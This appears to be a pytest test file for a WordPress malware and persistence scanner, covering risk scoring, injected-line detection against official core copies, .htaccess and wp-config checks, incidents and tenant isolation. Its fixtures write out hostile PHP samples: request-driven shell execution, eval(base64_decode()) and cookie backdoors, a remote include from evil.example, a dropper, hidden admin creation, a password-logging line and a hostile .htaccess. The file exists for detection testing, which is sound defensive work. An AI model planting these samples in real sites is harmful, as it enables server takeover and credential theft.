"""Phase 3: built-in code risk analysis (indicators, obfuscation, score, affected functions, explanation,
false-positive assessment), injected-line analysis against the official copy, confidence tiers, persistence checks,
incidents, the threats API, incremental behaviour and tenant isolation."""

from __future__ import annotations

import base64
import time

from sqlalchemy import select

from app.analysis import code_risk, persistence
from app.analysis.code_risk import analyse, analyse_injected, explain, obfuscation_metrics, tier
from app.db.base import utcnow
from app.db.session import platform_session
from app.models import CodeAnalysis, Incident, PersistenceFinding, RemediationAction
from tests.test_monitoring_flow import _connect, _scan, _website
from tests.test_remediation import wporg_files  # noqa: F401 - fixture
from tests.test_vendor import wp_site  # noqa: F401 - fixture

# ---------------------------------------------------------------- analyser


def _keys(src: bytes, path: str = "x.php") -> tuple[int, str | None, set[str]]:
    a = analyse(src, path)
    return a.score, a.level, a.keys


def test_indicators_and_scores():
    score, level, keys = _keys(b"<?php if(isset($_REQUEST['c'])){ system($_REQUEST['c']); }")
    assert level == "critical" and keys == {"request_exec"}
    assert _keys(b"<?php $cmd = $_POST['x'];\n$out = shell_exec($cmd);")[2] == {"request_exec"}, "through a variable"
    assert "request_exec" in _keys(b"<?php $o = `{$_GET['c']}`;")[2], "backticks"
    payload = base64.b64encode(b"echo 'pwned';" * 200)
    score, level, keys = _keys(b"<?php @error_reporting(0); @set_time_limit(0); eval(base64_decode('" + payload + b"'));")
    assert {"decode_execute", "obfuscation", "stealth"} <= keys and level == "critical"
    assert "hidden_admin" in _keys(
        b"<?php wp_insert_user(array('user_login'=>'support','user_pass'=>'x','role'=>'administrator'));")[2]
    assert "auth_bypass" in _keys(b"<?php if($_GET['k']=='z'){ wp_set_auth_cookie($_GET['id']); }")[2]
    assert "upload_write" in _keys(b"<?php move_uploaded_file($_FILES['f']['tmp_name'], $_POST['d']);")[2]
    assert "remote_include" in _keys(b"<?php include 'http://evil.example/x.txt';")[2]
    assert {"remote_payload", "dropper"} <= _keys(
        b"<?php $c = file_get_contents('http://45.9.1.2/p.txt'); file_put_contents('wp-cache.php', $c);")[2]
    assert "cloaking" in _keys(b"<?php if(preg_match('/googlebot/i', $_SERVER['HTTP_USER_AGENT'])) echo $links;")[2]


def test_legitimate_code_is_not_flagged():
    for src in (b"<?php $pdo->exec('CREATE TABLE x'); $r = curl_exec($ch); $wpdb->query('x');",
                b"<?php $d = wp_upload_dir(); move_uploaded_file($_FILES['f']['tmp_name'], $d['path'].'/a.jpg');",
                b"<?php echo esc_html($_GET['s']); add_action('init', 'my_init');",
                b"<?php $url = 'https://api.wordpress.org/x'; $r = wp_remote_get($url);"):
        assert _keys(src)[0] == 0, src
    # Patterns found in genuine WordPress/plugin code during the false-positive review (Markdown backticks in
    # docblocks, backtick-quoted SQL identifiers, assert(), the "Silence is golden" index stub, URLs with //).
    for src in (b"<?php\n/**\n * Defaults to `$_POST['user_login']` if not set.\n * Uses `system()`.\n */\nfunction f() {}",
                b"<?php $sql = $wpdb->prepare( \"`$column` = %s\", wp_unslash( $_GET['filter_by'][ $column ] ) );",
                b"<?php $chars = 'abc~`+=!@#'; $k = $_POST['k'];",
                b"<?php assert( $x < $n ); assert($bin !== false);",
                b"<?php fwrite( $file, \"<?php\\n// Silence is golden.\\n\" ); fwrite($fr, '<?php die(); ?>' . $buf);",
                b"<?php $u = 'https://example.org//a'; # comment with system($_GET['c'])\n echo $u;",
                b"<html><p>Example: <code>system($_GET['c'])</code></p></html>"):
        assert _keys(src)[0] == 0, src
    score, level, keys = _keys(b"<?php function nightly_backup(){ exec('mysqldump db > /tmp/b.sql'); }")
    assert (level, keys) == ("low", {"shell_functions"}), "possible but weak on its own"


def test_affected_functions_and_line_numbers():
    a = analyse(b"<?php\nfunction helper() { return 1; }\n\nfunction run_it() {\n  system($_POST['c']);\n}\n", "x.php")
    hit = a.indicators[0].hits[0]
    assert a.functions == ["run_it"] and hit.line == 5 and "system($_POST['c'])" in hit.excerpt


def test_obfuscation_metrics():
    hexed = "".join(f"\\x{ord(c):02x}" for c in "base64_decode") * 20
    m = obfuscation_metrics('<?php $f = "' + hexed + '"; ' + "goto a; " * 12)
    assert m["score"] >= 8 and m["escapes"] >= 200 and m["gotos"] == 12
    assert obfuscation_metrics("<?php echo 'hello world';")["score"] == 0


def test_hostile_input_is_analysed_quickly():
    started = time.monotonic()
    for blob in (b"<?php " + b"eval(" * 200_000, b"<?php '" + b"A" * 1_500_000, b"<?php " + b"$_GET[" * 100_000,
                 b"<?php " + (b"include " * 100_000)):
        analyse(blob, "x.php")
    assert time.monotonic() - started < 20


def test_only_injected_lines_count_and_auth_changes_are_recognised():
    official = (b"<?php\nfunction wp_check_password($p, $h) {\n  global $wp_hasher;\n  return $wp_hasher->CheckPassword($p, $h);\n}\n"
                b"function wp_maintenance() { exec('ls'); }\n")
    tampered = official.replace(b"  global $wp_hasher;\n",
                                b"  global $wp_hasher;\n  @file_put_contents('/tmp/.cache', $p . \"\\n\", FILE_APPEND);\n")
    a = analyse_injected(tampered, official, "wp-includes/pluggable.php")
    assert a.mode == "injected" and a.injected == [{"line": 4, "text": "  @file_put_contents('/tmp/.cache', $p . \"\\n\", FILE_APPEND);"}]
    assert "auth_function_change" in a.keys and "wp_check_password" in a.functions
    assert "shell_functions" not in a.keys, "the official exec() call is not counted"
    ex = explain(a, "wp-includes/pluggable.php", {"vendor": "modified", "release": "wordpress 6.7.1"})
    assert "Restore the official copy" in ex["remediation"] and "reset all administrator passwords" in ex["remediation"]
    assert ex["false_positive"]["likelihood"] == "unlikely"
    assert analyse_injected(official, official, "x.php").score == 0


def test_explanation_false_positive_assessment():
    weak = analyse(b"<?php exec('wp cron event run');", "wp-content/plugins/tools/cron.php")
    ex = explain(weak, "wp-content/plugins/tools/cron.php", {})
    assert ex["false_positive"]["likelihood"] == "possible" and "Reinstall the plugin" in ex["remediation"]
    enc = analyse(b"<?php // ionCube Loader\nsg_load('...'); eval($x);", "wp-content/plugins/p/lic.php")
    assert "commercial encoder" in explain(enc, "p.php", {})["false_positive"]["reason"]
    up = explain(analyse(b"<?php system($_GET['c']);", "u.php"), "wp-content/uploads/u.php",
                 {"locations": ["script_in_upload_dir"]})
    assert "quarantine" in up["remediation"]


def test_confidence_tiers():
    assert tier(antivirus=True, yara=False, level=None, genuine=False, injected=False) == "confirmed"
    assert tier(antivirus=False, yara=True, level="critical", genuine=False, injected=False) == "confirmed"
    assert tier(antivirus=False, yara=False, level="critical", genuine=False, injected=False) == "likely"
    assert tier(antivirus=False, yara=False, level="high", genuine=False, injected=True) == "likely"
    assert tier(antivirus=False, yara=False, level="high", genuine=False, injected=False,
                locations={"script_in_upload_dir"}) == "likely"
    assert tier(antivirus=False, yara=True, level=None, genuine=False, injected=False) == "suspicious"
    assert tier(antivirus=False, yara=False, level="high", genuine=False, injected=False) == "suspicious"
    assert tier(antivirus=False, yara=False, level="medium", genuine=False, injected=False) == "low"
    assert tier(antivirus=False, yara=True, level="critical", genuine=True, injected=False) is None, "genuine file"
    assert tier(antivirus=True, yara=False, level=None, genuine=True, injected=False) == "suspicious", "probable FP"


# ---------------------------------------------------------------- persistence checks

HOSTILE_HTACCESS = """# BEGIN WordPress
RewriteEngine On
RewriteRule ^index\\.php$ - [L]
RewriteCond %{REQUEST_FILENAME} !-f
RewriteRule . /index.php [L]
# END WordPress
AddHandler application/x-httpd-php .php .jpg
RewriteCond %{HTTP_REFERER} (google|bing) [NC]
RewriteRule ^(.*)$ https://pills.example.net/ [R=302,L]
php_value auto_prepend_file /home/u/public_html/wp-content/uploads/logo.ico
"""


def test_persistence_content_checks():
    found = {(f.check, f.severity) for f in persistence.check_config("public_html/.htaccess", HOSTILE_HTACCESS.encode(),
                                                                       "www.alpha-site.com")}
    assert found == {("htaccess_handler", "critical"), ("htaccess_redirect", "high"), ("auto_prepend", "high")}
    wordpress_default = HOSTILE_HTACCESS.split("AddHandler")[0].encode()
    assert persistence.check_config(".htaccess", wordpress_default, "alpha-site.com") == []
    assert persistence.check_config(".user.ini", b"auto_prepend_file = '/home/u/wordfence-waf.php'", "a.com") == [], \
        "the Wordfence firewall loader is recognised"
    files_match = b'<FilesMatch "\\.(png|gif)$">\nSetHandler application/x-httpd-php\n</FilesMatch>\n'
    assert persistence.check_config(".htaccess", files_match, "a.com")[0].check == "htaccess_handler"
    redirect_same_site = b"RewriteCond %{HTTP_USER_AGENT} mobile\nRewriteRule ^(.*)$ https://m.alpha-site.com/$1 [R]\n"
    assert [f.check for f in persistence.check_config(".htaccess", redirect_same_site, "alpha-site.com")] == [
        "htaccess_redirect"], "a different host (m.) is still reported for review"
    cfg = b"<?php\ndefine('DB_NAME','x');\nrequire_once ABSPATH . 'wp-settings.php';\n"
    assert persistence.check_wpconfig("wp-config.php", cfg) == []
    bad = cfg + b"@include '/home/u/public_html/wp-content/uploads/2024/01/logo.ico';\n"
    (f,) = persistence.check_wpconfig("wp-config.php", bad)
    assert f.severity == "critical" and f.evidence[0]["line"] == 4


# ---------------------------------------------------------------- end to end


def _threats(sess, tid, wid):
    r = sess.get(f"/api/v1/tenants/{tid}/websites/{wid}/threats")
    assert r.status_code == 200, r.text
    return r.json()


def _summary(wid):
    from app.models import FileSnapshot

    with platform_session() as db:
        snap = db.execute(select(FileSnapshot).where(FileSnapshot.website_id == wid)
                          .order_by(FileSnapshot.started_at.desc()).limit(1)).scalar_one()
        from app.models import ScanJob

        return db.get(ScanJob, snap.scan_job_id).result_summary


def test_scan_finds_risky_code_and_persistence(alice, sftp_server, sftp_root, bob):
    sess, tid = alice
    web = sftp_root / "public_html"
    (web / "wp-content/plugins/seo-tools").mkdir(parents=True)
    # Not matched by the YARA rules (input through a variable): only code analysis catches it.
    (web / "wp-content/plugins/seo-tools/seo.php").write_text("<?php\nfunction seo_ping() {\n  $c = $_POST['q'];\n"
                                                              "  echo shell_exec($c);\n}\n")
    (web / "wp-content/plugins/seo-tools/backup.php").write_text("<?php function b(){ exec('tar czf /tmp/b.tgz .'); }\n")
    (web / ".htaccess").write_text(HOSTILE_HTACCESS)
    (web / "wp-config.php").write_text("<?php\nrequire_once ABSPATH . 'wp-settings.php';\n"
                                       "include '/home/u/public_html/wp-content/uploads/logo.ico';\n")
    (web / "wp-content/mu-plugins").mkdir(parents=True)
    (web / "wp-content/mu-plugins/host-cache.php").write_text("<?php // hosting cache helper\n")
    acct = _connect(sess, tid, sftp_server)
    wid = _website(sess, tid, acct)
    assert _scan(sess, tid, wid) == ["succeeded"]

    rep = _threats(sess, tid, wid)
    files = {f["path"]: f for f in rep["files"]}
    seo = files["wp-content/plugins/seo-tools/seo.php"]
    assert seo["tier"] == "likely" and seo["risk_level"] == "critical"
    a = seo["analysis"]
    assert a["indicators"][0]["key"] == "request_exec" and a["indicators"][0]["lines"][0]["line"] == 4
    assert a["functions"] == ["seo_ping"] and a["false_positive"]["likelihood"] == "unlikely"
    assert files["wp-content/plugins/seo-tools/backup.php"]["tier"] == "low"
    assert rep["files"][0]["path"] == "wp-content/plugins/seo-tools/seo.php", "most serious first"

    checks = {c["key"]: c for c in rep["persistence"]["checks"]}
    assert checks["htaccess_handler"]["status"] == "attention" and checks["wpconfig_include"]["status"] == "attention"
    assert checks["mu_plugin"]["open_findings"] == 1 and checks["php_in_uploads"]["status"] == "passed"
    for blocked in ("wp_cron", "system_cron", "admin_accounts", "db_injection"):
        assert checks[blocked]["status"] == "not_checked" and "Needs" in checks[blocked]["detail"]
    mu = next(f for f in rep["persistence"]["findings"] if f["check"] == "mu_plugin")
    assert mu["severity"] == "low", "present at the first scan, no risky code"

    with platform_session() as db:
        incs = {i.dedupe_key.split(":")[0] + ":" + i.rule_key: i for i in db.execute(select(Incident)).scalars()}
    code_inc = incs["code_risk:code_risk_critical"]
    assert code_inc.severity == "high" and "seo.php" in code_inc.title
    assert "persistence:persistence_htaccess_handler" in incs and "persistence:persistence_wpconfig_include" in incs
    assert incs["persistence:persistence_htaccess_handler"].category == "suspected_compromise"
    assert not any(k.endswith("mu_plugin") for k in incs), "low-severity findings do not raise incidents"

    # Second scan, nothing changed: nothing re-analysed, findings kept, no new incidents.
    with platform_session() as db:
        before = db.execute(select(Incident)).scalars().all().__len__()
    assert _scan(sess, tid, wid) == ["succeeded"]
    assert _summary(wid)["code_risk"]["analysed"] == 0
    assert {f["path"] for f in _threats(sess, tid, wid)["files"]} == set(files)
    with platform_session() as db:
        assert len(db.execute(select(Incident)).scalars().all()) == before

    # Clean-up: backdoor removed, .htaccess fixed; a new mu-plugin appears (high: new since the last scan).
    (web / "wp-content/plugins/seo-tools/seo.php").unlink()
    (web / ".htaccess").write_text(HOSTILE_HTACCESS.split("AddHandler")[0])
    (web / "wp-content/mu-plugins/loader.php").write_text("<?php @include '/tmp/x';\n")
    assert _scan(sess, tid, wid) == ["succeeded"]
    rep = _threats(sess, tid, wid)
    assert "wp-content/plugins/seo-tools/seo.php" not in {f["path"] for f in rep["files"]}
    status = {(f["check"], f["path"]): f["status"] for f in rep["persistence"]["findings"]}
    assert status[("htaccess_handler", ".htaccess")] == "resolved"
    assert status[("wpconfig_include", "wp-config.php")] == "open", "unchanged file keeps its finding"
    new_mu = next(f for f in rep["persistence"]["findings"] if f["path"] == "wp-content/mu-plugins/loader.php")
    assert new_mu["severity"] == "high" and new_mu["title"] == "New must-use plugin"
    with platform_session() as db:
        assert db.execute(select(CodeAnalysis).where(CodeAnalysis.path.like("%seo.php"))).first() is None

    # Isolation.
    bsess, btid = bob
    assert bsess.get(f"/api/v1/tenants/{btid}/websites/{wid}/threats").status_code == 404
    from app.db.session import tenant_session

    with tenant_session(btid) as db:
        assert db.execute(select(CodeAnalysis)).first() is None
        assert db.execute(select(PersistenceFinding)).first() is None


def test_injected_code_in_an_official_file_is_isolated(alice, sftp_server, wp_site, wporg_files):  # noqa: F811
    sess, tid = alice
    (wp_site / "wp-admin" / "index.php").write_text(
        "<?php require_once __DIR__ . '/admin.php';\nif (isset($_COOKIE['k'])) { eval(base64_decode($_COOKIE['k'])); }\n")
    acct = _connect(sess, tid, sftp_server)
    wid = _website(sess, tid, acct)
    assert _scan(sess, tid, wid) == ["succeeded"]
    files = {f["path"]: f for f in _threats(sess, tid, wid)["files"]}
    idx = files["wp-admin/index.php"]
    a = idx["analysis"]
    assert a["mode"] == "injected" and a["official_ref"].startswith("WordPress 6.7.1")
    assert [x["line"] for x in a["injected"]] == [2]
    assert "Restore the official copy" in a["remediation"]
    assert idx["tier"] in ("likely", "confirmed")
    # A genuine core file that contains risky-looking code (see test_vendor) is not listed at all.
    assert "wp-includes/functions.php" not in files


def test_quarantined_file_coming_back_is_critical(alice, sftp_server, sftp_root):
    sess, tid = alice
    web = sftp_root / "public_html"
    acct = _connect(sess, tid, sftp_server)
    wid = _website(sess, tid, acct)
    assert _scan(sess, tid, wid) == ["succeeded"]
    with platform_session() as db:
        from app.models import Website

        w = db.get(Website, wid)
        db.add(RemediationAction(tenant_id=w.tenant_id, website_id=w.id, path="wp-content/uploads/x.php",
                                 action="quarantine", status="done", performed_at=utcnow()))
        db.commit()
    (web / "wp-content/uploads/x.php").write_text("<?php echo 1;\n")
    assert _scan(sess, tid, wid) == ["succeeded"]
    found = {f["check"]: f for f in _threats(sess, tid, wid)["persistence"]["findings"]}
    assert found["reappeared"]["severity"] == "critical"
    assert found["php_in_uploads"]["severity"] == "high"
    with platform_session() as db:
        keys = {i.rule_key for i in db.execute(select(Incident)).scalars()}
    assert "persistence_reappeared" in keys


def test_analyser_version_is_recorded():
    assert code_risk.ANALYSER_VERSION.startswith("cr-")
